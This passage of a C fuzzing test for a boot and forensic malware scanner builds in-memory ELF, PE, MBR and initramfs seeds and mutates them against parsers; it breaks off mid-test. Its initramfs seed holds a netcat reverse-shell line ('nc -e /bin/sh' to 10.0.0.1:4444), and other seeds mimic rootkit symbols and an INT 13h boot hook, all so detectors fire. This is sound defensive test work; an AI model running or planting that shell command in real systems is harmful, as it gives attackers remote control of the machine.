/**
 * @file test_fuzz.c
 * @brief Deterministic mutation fuzzer for Bootle binary parsers.
 *
 * Every parser gets a VALID seed built in memory, so mutations reach deep paths
 * (section/symbol tables, PE sections, certificate table, CPIO entries). Each
 * iteration hands the parser an exactly-sized heap copy so ASan catches over-reads.
 */
#include "test_framework.h"
#include "elf_analyzer.h"
#include "uefi_analyzer.h"
#include "initramfs_auditor.h"
#include "kernel_inspector.h"
#include "mbr_auditor.h"
#include "baseline.h"
#include "firmware_auditor.h"
#include "logger.h"
#include "reg_hive.h"
#include "rules_loader.h"
#include "hive_fixture.h"
#include "windows_boot.h"
#include "forensic_scan.h"
#include "ntfs_undelete.h"
#include "preload_scanner.h"
#include "inspect.h"
#include "inspect_fixture.h"
#define build_pe fixture_build_pe // this file has its own build_pe seed
#include "pe_fixture.h"
#include "tui/pane.h"
#undef build_pe
#include "vbox_resize.h"
#include "usb_monitor.h"

#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <sys/stat.h>
#include <unistd.h>

#define FUZZ_ITERATIONS 1500
#define FUZZ_MAX_LEN    4096

typedef struct {
    size_t off;
    size_t len;
} fuzz_region_t;

typedef struct {
    const uint8_t *data;
    size_t len;
    const fuzz_region_t *hot; // header/table regions to weight mutations toward
    size_t nhot;
} fuzz_seed_t;

typedef void (*fuzz_target_fn)(const uint8_t *buf, size_t len);

/* ---- Deterministic PRNG (xorshift64) ---- */

static uint64_t g_rng;

static uint64_t rng_next(void) {
    uint64_t x = g_rng;
    x ^= x << 13;
    x ^= x >> 7;
    x ^= x << 17;
    g_rng = x;
    return x;
}

static size_t rng_below(size_t n) {
    return n ? (size_t)(rng_next() % n) : 0;
}

static void put_le(uint8_t *p, uint64_t v, size_t width) {
    for (size_t i = 0; i < width; i++) p[i] = (uint8_t)(v >> (8 * i));
}

/* ---- Mutation engine ---- */

static size_t pick_offset(size_t n, const fuzz_seed_t *s) {
    switch (rng_next() % 4) {
    case 0:
    case 1:
        return rng_below(n < 256 ? n : 256);
    case 2:
        if (s->nhot) {
            const fuzz_region_t *r = &s->hot[rng_below(s->nhot)];
            size_t off = r->off + rng_below(r->len);
            if (off < n) return off;
        }
        return rng_below(n);
    default:
        return rng_below(n);
    }
}

static uint64_t interesting_int(size_t n) {
    const uint64_t vals[] = {
        0, 1, UINT64_MAX, (uint64_t)INT32_MAX, (uint64_t)INT32_MAX + 1, (uint64_t)INT64_MAX,
        0xFFFF, (uint64_t)n - 1, (uint64_t)n, (uint64_t)n + 1, (uint64_t)n / 2, (uint64_t)n + 64,
    };
    return vals[rng_below(sizeof(vals) / sizeof(vals[0]))];
}

static void mutate(uint8_t *w, size_t *len, const fuzz_seed_t *s) {
    static const uint8_t interesting8[] = {0x00, 0xFF, 0x7F, 0x80};
    size_t n = *len;
    if (n == 0) return;

    switch (rng_next() % 7) {
    case 0: // bit flip
        w[pick_offset(n, s)] ^= (uint8_t)(1U << rng_below(8));
        break;
    case 1: // interesting byte
        w[pick_offset(n, s)] = interesting8[rng_below(sizeof(interesting8))];
        break;
    case 2:
    case 3:
    case 4: { // interesting 16/32/64-bit integer
        size_t width = (size_t)2 << rng_below(3);
        if (n < width) break;
        size_t off = pick_offset(n, s);
        if (off > n - width) off = n - width;
        put_le(w + off, interesting_int(n), width);
        break;
    }
    case 5: // truncation
        *len = rng_below(n + 1);
        break;
    default: { // splice a seed chunk at a random position (may grow the buffer)
        size_t src = rng_below(s->len);
        size_t chunk = 1 + rng_below(64);
        if (chunk > s->len - src) chunk = s->len - src;
        size_t dst = rng_below(n + 1);
        if (dst + chunk > FUZZ_MAX_LEN) chunk = FUZZ_MAX_LEN - dst;
        memcpy(w + dst, s->data + src, chunk);
        if (dst + chunk > n) *len = dst + chunk;
        break;
    }
    }
}

/* Returns false only on allocation failure. */
static bool fuzz_run(fuzz_target_fn target, const fuzz_seed_t *seeds, size_t nseeds, uint64_t rng_seed) {
    static uint8_t work[FUZZ_MAX_LEN];
    g_rng = rng_seed;

    for (size_t iter = 0; iter < FUZZ_ITERATIONS; iter++) {
        const fuzz_seed_t *s = &seeds[iter % nseeds];
        memcpy(work, s->data, s->len);
        size_t len = s->len;
        size_t rounds = 1 + rng_below(4);
        for (size_t r = 0; r < rounds; r++) mutate(work, &len, s);

        uint8_t *buf = malloc(len ? len : 1);
        if (!buf) return false;
        memcpy(buf, work, len);
        target(buf, len);
        free(buf);
    }
    return true;
}

/* ---- Seeds ---- */

/* ELF64 ET_REL: .shstrtab@0x40, .strtab@0x80, .modinfo@0xC0, .symtab@0x140, .text@0x1A0, shdrs@0x1C0. */
#define ELF_SHOFF 0x1C0
#define ELF_SHNUM 6

static void elf_shdr(uint8_t *b, size_t idx, uint32_t name, uint32_t type, uint64_t flags,
                     uint64_t off, uint64_t size, uint32_t link, uint32_t info, uint64_t entsize) {
    uint8_t *h = b + ELF_SHOFF + idx * 64;
    put_le(h + 0, name, 4);
    put_le(h + 4, type, 4);
    put_le(h + 8, flags, 8);
    put_le(h + 24, off, 8);
    put_le(h + 32, size, 8);
    put_le(h + 40, link, 4);
    put_le(h + 44, info, 4);
    put_le(h + 48, 1, 8);
    put_le(h + 56, entsize, 8);
}

static void elf_sym(uint8_t *b, size_t idx, uint32_t name, uint8_t st_info, uint16_t shndx, uint64_t value) {
    uint8_t *s = b + 0x140 + idx * 24;
    put_le(s + 0, name, 4);
    s[4] = st_info;
    put_le(s + 6, shndx, 2);
    put_le(s + 8, value, 8);
    put_le(s + 16, 8, 8);
}

static size_t build_elf(uint8_t *b) {
    // .strtab renamed: the parser must follow symtab.sh_link, as the kernel does.
    static const char shstrtab[] = "\0.shstrtab\0.symtab\0.strtaX\0.modinfo\0.text";
    static const char strtab[] = "\0sys_call_table\0init_module\0hide_pid";
    // NUL padding before license= must be skipped, not read as the end.
    static const char modinfo[] = "author=x\0\0\0license=GPL\0author=fuzz\0description=seed\0vermagic=6.1.0 SMP\0srcversion=ABC\0depends=";

    memset(b, 0, FUZZ_MAX_LEN);
    b[0] = 0x7F; b[1] = 'E'; b[2] = 'L'; b[3] = 'F';
    b[4] = 2; b[5] = 1; b[6] = 1;          // ELFCLASS64, LSB, EV_CURRENT
    put_le(b + 16, 1, 2);                  // ET_REL
    put_le(b + 18, 62, 2);                 // EM_X86_64
    put_le(b + 20, 1, 4);
    put_le(b + 40, ELF_SHOFF, 8);          // e_shoff
    put_le(b + 52, 64, 2);                 // e_ehsize
    put_le(b + 58, 64, 2);                 // e_shentsize
    put_le(b + 60, ELF_SHNUM, 2);
    put_le(b + 62, 1, 2);                  // e_shstrndx

    memcpy(b + 0x40, shstrtab, sizeof(shstrtab));
    memcpy(b + 0x80, strtab, sizeof(strtab));
    memcpy(b + 0xC0, modinfo, sizeof(modinfo));
    elf_sym(b, 1, 1, 0x11, 5, 0x1000);     // GLOBAL OBJECT sys_call_table
    elf_sym(b, 2, 16, 0x12, 5, 0x0);       // GLOBAL FUNC init_module
    elf_sym(b, 3, 28, 0x02, 5, 0x10);      // LOCAL FUNC hide_pid
    memset(b + 0x1A0, 0xC3, 0x20);

    elf_shdr(b, 1, 1, 3, 0, 0x40, sizeof(shstrtab), 0, 0, 0);       // .shstrtab
    elf_shdr(b, 2, 11, 2, 0, 0x140, 4 * 24, 3, 1, 24);              // .symtab
    elf_shdr(b, 3, 19, 3, 0, 0x80, sizeof(strtab), 0, 0, 0);        // .strtab
    elf_shdr(b, 4, 27, 1, 2, 0xC0, sizeof(modinfo), 0, 0, 0);       // .modinfo
    elf_shdr(b, 5, 36, 1, 6, 0x1A0, 0x20, 0, 0, 0);                 // .text
    return ELF_SHOFF + ELF_SHNUM * 64;
}

/* The same tables as build_elf, as ELF32: symbols and headers rewritten in their 32-bit layout. */
static size_t build_elf32(uint8_t *b) {
    static uint8_t e64[FUZZ_MAX_LEN];
    build_elf(e64);
    memcpy(b, e64, FUZZ_MAX_LEN);
    b[4] = 1;                              // ELFCLASS32
    memset(b + 24, 0, 40);
    put_le(b + 32, ELF_SHOFF, 4);          // e_shoff
    put_le(b + 40, 52, 2);                 // e_ehsize
    put_le(b + 46, 40, 2);                 // e_shentsize
    put_le(b + 48, ELF_SHNUM, 2);
    put_le(b + 50, 1, 2);                  // e_shstrndx
    memset(b + 0x140, 0, 4 * 24);
    memset(b + ELF_SHOFF, 0, ELF_SHNUM * 64);
    for (size_t i = 0; i < 4; i++) {
        memcpy(b + 0x140 + i * 16, e64 + 0x140 + i * 24, 4);       // st_name
        memcpy(b + 0x140 + i * 16 + 12, e64 + 0x140 + i * 24 + 4, 4); // st_info, st_other, st_shndx
    }
    for (size_t i = 0; i < ELF_SHNUM; i++) {
        const uint8_t *h = e64 + ELF_SHOFF + i * 64;
        uint8_t *n = b + ELF_SHOFF + i * 40;
        memcpy(n, h, 8);                   // sh_name, sh_type
        memcpy(n + 16, h + 24, 4);         // sh_offset
        memcpy(n + 20, h + 32, 4);         // sh_size
        memcpy(n + 24, h + 40, 4);         // sh_link
    }
    put_le(b + ELF_SHOFF + 2 * 40 + 20, 4 * 16, 4);  // .symtab holds 16-byte symbols
    return ELF_SHOFF + ELF_SHNUM * 40;
}

/* PE image: headers 0x200, .text@0x200 and shim's long-named .vendor_cert@0x300 (0x100 each), WIN_CERTIFICATE@0x400
 * (0x80), then the COFF string table that names .vendor_cert. */
static size_t build_pe(uint8_t *b, bool pe32_plus) {
    memset(b, 0, FUZZ_MAX_LEN);
    b[0] = 'M'; b[1] = 'Z'; b[0x3C] = 0x80;
    b[0x80] = 'P'; b[0x81] = 'E';
    size_t coff = 0x84, opt = coff + 20;
    put_le(b + coff, pe32_plus ? 0x8664 : 0x14C, 2);
    b[coff + 2] = 2;                                   // NumberOfSections
    b[coff + 16] = pe32_plus ? 0xF0 : 0xE0;            // SizeOfOptionalHeader
    b[opt] = 0x0b; b[opt + 1] = pe32_plus ? 0x02 : 0x01;
    put_le(b + opt + 16, 0x1000, 4);                   // AddressOfEntryPoint
    put_le(b + opt + 56, 0x3000, 4);                   // SizeOfImage
    put_le(b + opt + 60, 0x200, 4);                    // SizeOfHeaders
    put_le(b + opt + 64, 0x2211, 4);                   // CheckSum
    b[opt + 68] = 10;                                  // EFI application
    b[opt + (pe32_plus ? 108 : 92)] = 16;              // NumberOfRvaAndSizes
    size_t dir = opt + (pe32_plus ? 112 : 96) + 32;    // Security directory
    put_le(b + dir, 0x400, 4);
    put_le(b + dir + 4, 0x80, 4);

    size_t sect = opt + (pe32_plus ? 0xF0 : 0xE0);
    for (size_t i = 0; i < 2; i++) {
        uint8_t *e = b + sect + i * 40;
        memcpy(e, i ? "/4" : ".text", i ? 2 : 5);
        put_le(e + 8, 0x100, 4);                       // VirtualSize
        put_le(e + 12, 0x1000 * (i + 1), 4);           // VirtualAddress
        put_le(e + 16, 0x100, 4);                      // SizeOfRawData
        put_le(e + 20, 0x200 + 0x100 * i, 4);          // PointerToRawData
    }
    for (size_t i = 0x200; i < 0x400; i++) b[i] = (uint8_t)i;
    put_le(b + 0x300, 0x40, 4);                        // vendor_cert: authorized size
    put_le(b + 0x308, 0x10, 4);                        // and offset
    put_le(b + coff + 8, 0x480, 4);                    // PointerToSymbolTable, no symbols: string table here
    put_le(b + 0x480, 17, 4);
    memcpy(b + 0x484, ".vendor_cert", 13);

    put_le(b + 0x400, 0x80, 4);                        // dwLength
    put_le(b + 0x404, 0x0200, 2);                      // WIN_CERT_REVISION_2_0
    put_le(b + 0x406, 0x0002, 2);                      // WIN_CERT_TYPE_PKCS_SIGNED_DATA
    memset(b + 0x408, 0xC5, 0x78);
    return 0x491;
}

static size_t build_mbr(uint8_t *b) {
    memset(b, 0, FUZZ_MAX_LEN);
    b[0] = 0xEB; b[1] = 0x63; b[2] = 0x90;
    memcpy(b + 0x180, "GRUB \0Geom\0Hard Disk\0Read\0 Error", 32);
    put_le(b + 0x1B8, 0xDEADBEEF, 4);                  // disk signature
    uint8_t *p = b + 0x1BE;
    p[0] = 0x80; p[4] = 0x83;
    put_le(p + 8, 2048, 4);
    put_le(p + 12, 0x100000, 4);
    p += 16;
    p[4] = 0x07;
    put_le(p + 8, 0x100800, 4);
    put_le(p + 12, 0x200000, 4);
    b[510] = 0x55; b[511] = 0xAA;
    return 512;
}

static size_t build_vbr(uint8_t *b) {
    memset(b, 0, FUZZ_MAX_LEN);
    b[0] = 0xEB; b[1] = 0x52; b[2] = 0x90;
    memcpy(b + 3, "NTFS    ", 8);
    put_le(b + 11, 512, 2);                            // bytes per sector
    b[13] = 8;                                         // sectors per cluster
    b[21] = 0xF8;                                      // media descriptor
    put_le(b + 0x28, 0x1FFFFF, 8);                     // total sectors
    put_le(b + 0x30, 0xC0000, 8);                      // $MFT cluster
    memcpy(b + 0x54, "\xFA\x33\xC0\x8E\xD0\xBC\x00\x7C", 8);
    b[510] = 0x55; b[511] = 0xAA;
    return 512;
}

/* Four-sector post-MBR gap: INT 13h hook stub with real-mode stack setup so the code heuristic fires. */
static size_t build_gap(uint8_t *b) {
    static const uint8_t stub[] = { 0xFA, 0x31, 0xC0, 0x8E, 0xD0, 0xBC, 0x00, 0x7C, 0xFB,  /* cli; xor ax,ax; mov ss,ax; mov sp,7c00; sti */
                                    0xA3, 0x4C, 0x00, 0xCD, 0x13 };                        /* mov [004c],ax; int 13h */
    memset(b, 0, FUZZ_MAX_LEN);
    for (size_t sec = 0; sec < 4; sec++) {
        uint8_t *s = b + sec * 512;
        memcpy(s, stub, sizeof(stub));
        for (size_t i = sizeof(stub); i < 64; i++) s[i] = (uint8_t)(i * 7 + sec);
    }
    return 4 * 512;
}

static size_t cpio_entry(uint8_t *b, size_t off, const char *name, const char *data) {
    char hdr[111];
    size_t namesize = strlen(name) + 1, filesize = strlen(data);
    snprintf(hdr, sizeof(hdr), "070701%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X",
             1U, 0100755U, 0U, 0U, 1U, 0U, (unsigned)filesize, 0U, 0U, 0U, 0U, (unsigned)namesize, 0U);
    memcpy(b + off, hdr, 110);
    memcpy(b + off + 110, name, namesize);
    off = (off + 110 + namesize + 3) & ~(size_t)3;
    memcpy(b + off, data, filesize);
    return (off + filesize + 3) & ~(size_t)3;
}

static size_t build_cpio(uint8_t *b, fuzz_region_t *hot, size_t *nhot) {
    memset(b, 0, FUZZ_MAX_LEN);
    size_t off = 0;
    hot[0] = (fuzz_region_t){off, 110};
    off = cpio_entry(b, off, "init", "#!/bin/sh\nmount -t proc proc /proc\nexec /sbin/init\n");
    hot[1] = (fuzz_region_t){off, 110};
    off = cpio_entry(b, off, "scripts/local-top/net.sh", "#!/bin/sh\nnc -e /bin/sh 10.0.0.1 4444\n");
    hot[2] = (fuzz_region_t){off, 110};
    off = cpio_entry(b, off, "TRAILER!!!", "");
    *nhot = 3;
    return off;
}

/* ---- Targets ---- */

static void target_elf(const uint8_t *buf, size_t len) {
    elf_binary_info_t info;
    memset(&info, 0, sizeof(info));
    if (elf_parse_buffer(buf, len, &info) == BOOTLE_OK) elf_free_info(&info);
}

/* The ELF seed ends in a signature block, so mutants reach the signature check, symbol rules and modinfo. */
static void target_lkm(const uint8_t *buf, size_t len) {
    static kernel_scan_result_t res;
    bool is_signed;
    char sha[65];
    res.threats_detected = 0;
    (void)kernel_inspect_lkm_buffer("x.ko", buf, len, &res, &is_signed, sha);
}

static void target_pe(const uint8_t *buf, size_t len) {
    pe_efi_info_t info;
    if (uefi_parse_pe_buffer(buf, len, &info) != BOOTLE_OK) return;
    authenticode_verify(buf, len, &info);
    if (info.vendor_cert_size) authenticode_chains_to(buf, len, &info, buf + info.vendor_cert_ptr, info.vendor_cert_size);
}

static const uint8_t *g_cat_ca;
static size_t g_cat_ca_len;
static EVP_PKEY *g_cat_key;
static X509 *g_cat_cert;

/* buf is a mutated CTL, re-signed so the mutant passes the signature check and reaches the CTL walk. */
static void target_catalog(const uint8_t *buf, size_t len) {
    static uint8_t cat[FUZZ_MAX_LEN + 2048];
    uint8_t out[4][32];
    size_t clen = fixture_sign_ctl(cat, sizeof(cat), g_cat_key, g_cat_cert, buf, len);
    if (clen) authenticode_catalog_hashes(cat, clen, g_cat_ca, g_cat_ca_len, out, 4);
    authenticode_catalog_hashes(buf, len, NULL, 0, out, 4);
}

static inspect_sample_t g_meta;

static void target_inspect_meta(const uint8_t *buf, size_t len) {
    inspect_parse_meta(buf, len, &g_meta);
    if (g_meta.import_count > INSPECT_MAX_IMPORTS || g_meta.imports_total < g_meta.import_count ||
        g_meta.entry_offset >= (int64_t)len || memchr(g_meta.arch, 0, sizeof(g_meta.arch)) == NULL ||
        memchr(g_meta.signer, 0, sizeof(g_meta.signer)) == NULL)
        abort();
    for (int i = 0; i < g_meta.import_count; i++)
        for (const char *c = g_meta.imports[i]; *c; c++)
            if (*c < 0x20 || *c > 0x7e) abort();
}

static void target_mbr(const uint8_t *buf, size_t len) {
    mbr_scan_result_t res;
    memset(&res, 0, sizeof(res));
    (void)mbr_audit_buffer(buf, len, "/dev/fuzz_disk", &res);
}

static void target_vbr(const uint8_t *buf, size_t len) {
    mbr_scan_result_t res;
    memset(&res, 0, sizeof(res));
    (void)mbr_audit_vbr_buffer(buf, len, 2048, "/dev/fuzz_part", &res);
}

static void target_gap(const uint8_t *buf, size_t len) {
    mbr_scan_result_t res;
    memset(&res, 0, sizeof(res));
    (void)mbr_audit_gap_buffer(buf, len, 1, "/dev/fuzz_disk", &res);
}

static void target_initramfs(const uint8_t *buf, size_t len) {
    initramfs_scan_result_t res;
    (void)initramfs_audit_buffer(buf, len, &res);
}

static void target_bzip2_len(const uint8_t *buf, size_t len) {
    size_t n = initramfs_bzip2_len(buf, len);
    if (n > len || (len > 0 && n == 0)) abort();
}

/* ---- Tests: each asserts its seed parses deeply, then fuzzes it ---- */

static baseline_t g_baseline;

static void target_baseline(const uint8_t *buf, size_t len) {
    (void)baseline_parse((const char *)buf, len, &g_baseline);
}

static void target_tpm_log(const uint8_t *buf, size_t len) {
    uint8_t apps[8][32];
    (void)firmware_tpm_log_apps(buf, len, apps, 8);
}

static void target_volatility(const uint8_t *buf, size_t len) {
    volatility_row_t rows[4];
    int n;
    (void)rules_parse_volatility((const char *)buf, len, rows, 4, &n);
}

/* Disk labels reach --list-drives JSON: the output must hold no raw control byte and only well-formed UTF-8. */
static bool g_drives_bad;
static void target_drives_json(const uint8_t *buf, size_t len) {
    static disk_discovery_result_t res;
    static char out[8192];
    disk_partition_t *p = &res.partitions[0];
    res.count = 1;
    size_t n = len < sizeof(p->label) - 1 ? len : sizeof(p->label) - 1;
    memcpy(p->label, buf, n), p->label[n] = '\0';
    n = len < sizeof(p->fs_type) - 1 ? len : sizeof(p->fs_type) - 1;
    memcpy(p->fs_type, buf, n), p->fs_type[n] = '\0';
    FILE *fp = fmemopen(out, sizeof(out), "w");
    if (!fp) return;
    pane_write_drives_json(fp, &res);
    long end = ftell(fp);
    fclose(fp);
    for (long i = 0; i < end; i++) {
        unsigned char c = (unsigned char)out[i];
        int k = c < 0x80 ? 0 : (c & 0xE0) == 0xC0 ? 1 : (c & 0xF0) == 0xE0 ? 2 : (c & 0xF8) == 0xF0 ? 3 : -1;
        if ((c < 0x20 && c != '\n') || k < 0 || (k == 0 && c >= 0x80)) g_drives_bad = true;
        for (; k > 0; k--)
            if (++i >= end || ((unsigned char)out[i] & 0xC0) != 0x80) g_drives_bad = true;
    }
}

/* mdadm --examine output is parsed as text from a hostile superblock: whatever it holds, a UUID is 35 safe bytes. */
static bool g_mduuid_bad;
static void target_mdadm_uuid(const uint8_t *buf, size_t len) {
    char txt[512], uuid[MDADM_UUID_LEN + 1];
    size_t n = len < sizeof(txt) - 1 ? len : sizeof(txt) - 1;
    memcpy(txt, buf, n), txt[n] = '\0';
    if (disk_mdadm_parse_uuid(txt, uuid, sizeof(uuid)) != BOOTLE_OK) return;
    for (size_t i = 0; i < MDADM_UUID_LEN; i++)
        if (!(uuid[i] == ':' || (uuid[i] >= '0' && uuid[i] <= '9') || (uuid[i] >= 'a' && uuid[i] <= 'f'))) g_mduuid_bad = true;
}

/* xrandr output names end up in xrandr argv: whatever the text holds, a parsed name is [A-Za-z0-9._-] only. */
static bool g_xrandr_bad;
static void target_xrandr_output(const uint8_t *buf, size_t len) {
    char txt[512], name[32];
    size_t n = len < sizeof(txt) - 1 ? len : sizeof(txt) - 1;
    memcpy(txt, buf, n), txt[n] = '\0';
    if (!vbox_resize_parse_xrandr_output(txt, name, sizeof(name))) return;
    if (name[0] == '\0' || name[0] == '-') g_xrandr_bad = true;
    for (const char *c = name; *c; c++)
        if (!strchr("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._-", *c)) g_xrandr_bad = true;
}

/* Kernel uevents are parsed from a netlink datagram: a parsed event names a block device with a non-empty, '/'-free name. */
static bool g_uevent_bad;
static void target_usb_uevent(const uint8_t *buf, size_t len) {
    usb_uevent_t ev;
    if (!usb_monitor_parse_uevent((const char *)buf, len, &ev)) return;
    size_t n = strnlen(ev.devname, sizeof(ev.devname));
    if (n == 0 || n >= sizeof(ev.devname) || strchr(ev.devname, '/') || strcmp(ev.subsystem, "block") != 0 ||
        ev.action == USB_EVT_NONE)
        g_uevent_bad = true;
}

/* bootle-meta: a parsed UUID is non-empty or absent, NUL-terminated and never holds '/' (it is joined into a path). */
static bool g_meta_bad;
static void target_bootle_meta(const uint8_t *buf, size_t len) {
    bootle_meta_t m, ram = {"1.4.2", 1, "2026-01-01-00-00-00-00"};
    if (!usb_monitor_parse_meta((const char *)buf, len, &m)) return;
    if (strnlen(m.iso_uuid, sizeof(m.iso_uuid)) >= sizeof(m.iso_uuid) || strchr(m.iso_uuid, '/') ||
        strnlen(m.version, sizeof(m.version)) >= sizeof(m.version) || m.schema < 0 || m.schema > 999 ||
        usb_monitor_compare_meta(&ram, &m) > USB_COMPAT_UNKNOWN)
        g_meta_bad = true;
}

/* /run/bootle-boot-usb.id: every parsed field is NUL-terminated within its size and holds printable ASCII only. */
static bool g_hw_id_bad;
static bool hw_field_bad(const char *v, size_t cap) {
    size_t n = strnlen(v, cap);
    if (n >= cap || (n && (v[0] == ' ' || v[n - 1] == ' '))) return true;
    for (size_t i = 0; i < n; i++)
        if (v[i] < 0x20 || v[i] > 0x7e) return true;
    return false;
}
static void target_usb_hw_id(const uint8_t *buf, size_t len) {
    usb_hw_id_t hw;
    bool ok = usb_monitor_parse_hw_id((const char *)buf, len, &hw);
    char label[192];
    usb_monitor_format_hw_label(&hw, label, sizeof(label));
    if (hw_field_bad(hw.vid, sizeof(hw.vid)) || hw_field_bad(hw.pid, sizeof(hw.pid)) ||
        hw_field_bad(hw.serial, sizeof(hw.serial)) || hw_field_bad(hw.manufacturer, sizeof(hw.manufacturer)) ||
        hw_field_bad(hw.product, sizeof(hw.product)) || ok != (hw.vid[0] && hw.pid[0]) ||
        strnlen(label, sizeof(label)) >= sizeof(label) || (ok && !usb_monitor_hw_matches(&hw, &hw)))
        g_hw_id_bad = true;
}

static void target_yara_version(const uint8_t *buf, size_t len) {
    (void)rules_yara_version((const char *)buf, len);
}

static void target_ifd(const uint8_t *buf, size_t len) {
    (void)firmware_ifd_descriptor_writable(buf, len);
}

/* Mutations hit the cells; the base block is fixed so the root offset stays reachable. */
static uint8_t g_hive[0x1000 + FUZZ_MAX_LEN];

static void hive_walk(const reg_hive_t *h, uint32_t key, int depth) {
    char name[64], s[64];
    uint32_t x;
    (void)reg_hive_dword(h, key, "Start", &x);
    (void)reg_hive_string(h, key, "ImagePath", s, sizeof(s));
    (void)reg_hive_subkey(h, key, "Services");
    for (uint32_t i = 0; depth < 4 && reg_hive_value_name_at(h, key, i, name, sizeof(name)); i++)
        (void)reg_hive_string(h, key, name, s, sizeof(s));
    for (uint32_t i = 0, k; depth < 4 && (k = reg_hive_subkey_at(h, key, i, name, sizeof(name))) != 0; i++)
        hive_walk(h, k, depth + 1);
}

static void target_hive(const uint8_t *buf, size_t len) {
    memcpy(g_hive + 0x1000, buf, len);
    reg_hive_t h;
    if (reg_hive_open(g_hive, 0x1000 + len, &h) == BOOTLE_OK) hive_walk(&h, reg_hive_root(&h), 0);
}

/* EVTX: file header and chunk tail fixed; mutations hit the chunk header and first records. */
static uint8_t g_evtx[4096 + 65536];

static void target_evtx(const uint8_t *buf, size_t len) {
    memset(g_evtx + 4096, 0, FUZZ_MAX_LEN);
    memcpy(g_evtx + 4096, buf, len);
    uint64_t n;
    (void)winboot_evtx_scan(g_evtx, sizeof(g_evtx), &n);
    (void)winboot_evtx_scan(g_evtx, 4096 + len, &n);
}

/* Run value / service ImagePath text, NUL-terminated in an exactly-sized heap copy. */
static void target_command(const uint8_t *buf, size_t len) {
    char *s = malloc(len + 1);
    if (!s) return;
    memcpy(s, buf, len);
    s[len] = '\0';
    (void)winboot_suspect_command(s);
    free(s);
}

/* Task Scheduler XML: the parser takes raw bytes (UTF-8 or UTF-16LE), no NUL terminator. */
static void target_task_xml(const uint8_t *buf, size_t len) {
    uint8_t *s = malloc(len ? len : 1);
    if (!s) return;
    memcpy(s, buf, len);
    char cmd[128];
    (void)winboot_inspect_task_xml(s, len, cmd, sizeof(cmd));
    free(s);
}

/* Target os-release and host cpuinfo / meminfo / DMI text: one mutated file read by every text parser. */
static char g_text_root[64];

static void put_text(const char *rel, const uint8_t *buf, size_t len) {
    char path[160];
    snprintf(path, sizeof(path), "%s/%s", g_text_root, rel);
    FILE *f = fopen(path, "wb");
    if (!f) return;
    if (len) (void)fwrite(buf, 1, len, f);
    fclose(f);
}

static void target_system_text(const uint8_t *buf, size_t len) {
    static const char *const files[] = {"etc/os-release", "cpuinfo", "meminfo", "dmi/sys_vendor", "dmi/bios_version"};
    for (size_t i = 0; i < sizeof(files) / sizeof(files[0]); i++) put_text(files[i], buf, len);
    char os[128], ver[64], build[64], dmi[96], cpu[96], mem[96];
    forensic_detect_target_os(g_text_root, false, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    snprintf(dmi, sizeof(dmi), "%s/dmi", g_text_root);
    snprintf(cpu, sizeof(cpu), "%s/cpuinfo", g_text_root);
    snprintf(mem, sizeof(mem), "%s/meminfo", g_text_root);
    forensic_case_summary_t sum;
    memset(&sum, 0, sizeof(sum));
    forensic_collect_host_profile(dmi, cpu, mem, &sum);
}

static void target_mft(const uint8_t *buf, size_t len) {
    static uint8_t rec[1024];
    if (len < sizeof(rec)) return;
    memcpy(rec, buf, sizeof(rec));  // the parser rewrites fixups in place
    ntfs_record_t r;
    (void)ntfs_parse_record(rec, sizeof(rec), &r);
}

static preload_conf_kind_t g_conf_kind;

/* A persistence config file, copied into len + 1 bytes: the line reader cuts lines in place and ends at buf[len]. The
 * root does not exist, so nothing on the build host is read. */
static void target_preload_conf(const uint8_t *buf, size_t len) {
    char *s = malloc(len + 1);
    if (!s) return;
    memcpy(s, buf, len);
    s[len] = '\0';
    static preload_scan_result_t res;
    memset(&res, 0, sizeof(res));
    preload_scan_conf_buffer(g_conf_kind, "/nonexistent-bootle-fuzz", "/nonexistent-bootle-fuzz/etc/pam.d/sshd", s, len,
                             &res);
    free(s);
}

static uint8_t g_seed_a[FUZZ_MAX_LEN];
static uint8_t g_seed_b[FUZZ_MAX_LEN];

static void test_fuzz_elf_parser(void) {
    TEST_START("test_fuzz_elf_parser");
    size_t len = build_elf(g_seed_a);
    static const fuzz_region_t hot[] = {{0x140, 4 * 24}, {ELF_SHOFF, ELF_SHNUM * 64}};

    elf_binary_info_t info;
    ASSERT_INT_EQ(elf_parse_buffer(g_seed_a, len, &info), BOOTLE_OK, "ELF seed parses");
    bool deep = info.section_count == ELF_SHNUM && info.symbol_count == 4 && info.modinfo.has_modinfo &&
                strcmp(info.modinfo.license, "GPL") == 0 && elf_find_symbol(&info, "sys_call_table") != NULL;
    elf_free_info(&info);
    ASSERT_TRUE(deep, "ELF seed reaches section, symbol and modinfo tables");

    fuzz_seed_t seed = {g_seed_a, len, hot, 2};
    ASSERT_TRUE(fuzz_run(target_elf, &seed, 1, 0x9E3779B97F4A7C15ULL), "ELF fuzz run");

    static const char magic[] = "~Module signature appended~\n";
    memcpy(g_seed_b, g_seed_a, len);
    uint8_t *sig = g_seed_b + len;
    memset(sig, 0, 300 + 12);
    memcpy(sig, "\x30\x82\x01\x28", 4);  // DER SEQUENCE of 296 bytes
    sig[302] = 2;                         // PKEY_ID_PKCS7
    sig[310] = 1;                         // sig_len 300, big-endian
    sig[311] = 44;
    memcpy(sig + 312, magic, sizeof(magic) - 1);
    size_t lkm_len = len + 312 + sizeof(magic) - 1;
    static kernel_scan_result_t kres;
    bool is_signed = false;
    char sha[65] = "";
    ASSERT_INT_EQ(kernel_inspect_lkm_buffer("x.ko", g_seed_b, lkm_len, &kres, &is_signed, sha), BOOTLE_OK, "Module seed");
    ASSERT_TRUE(is_signed && kres.threats_detected > 0, "Module seed reaches the signature and symbol rules");
    const fuzz_region_t lkm_hot[] = {{0x140, 4 * 24}, {len, 4}, {len + 300, 12}};
    fuzz_seed_t lkm_seed = {g_seed_b, lkm_len, lkm_hot, 3};
    ASSERT_TRUE(fuzz_run(target_lkm, &lkm_seed, 1, 0xA0761D6478BD642FULL), "Module fuzz run");

    g_seed_a[18] = 247;  // EM_BPF: every section name goes through the BPF hook-section check
    ASSERT_INT_EQ(elf_parse_buffer(g_seed_a, len, &info), BOOTLE_OK, "EM_BPF seed parses");
    bool ebpf = info.is_ebpf;
    elf_free_info(&info);
    ASSERT_TRUE(ebpf, "EM_BPF seed is a BPF object");
    ASSERT_TRUE(fuzz_run(target_elf, &seed, 1, 0x2545F4914F6CDD1DULL), "EM_BPF fuzz run");

    size_t len32 = build_elf32(g_seed_b);
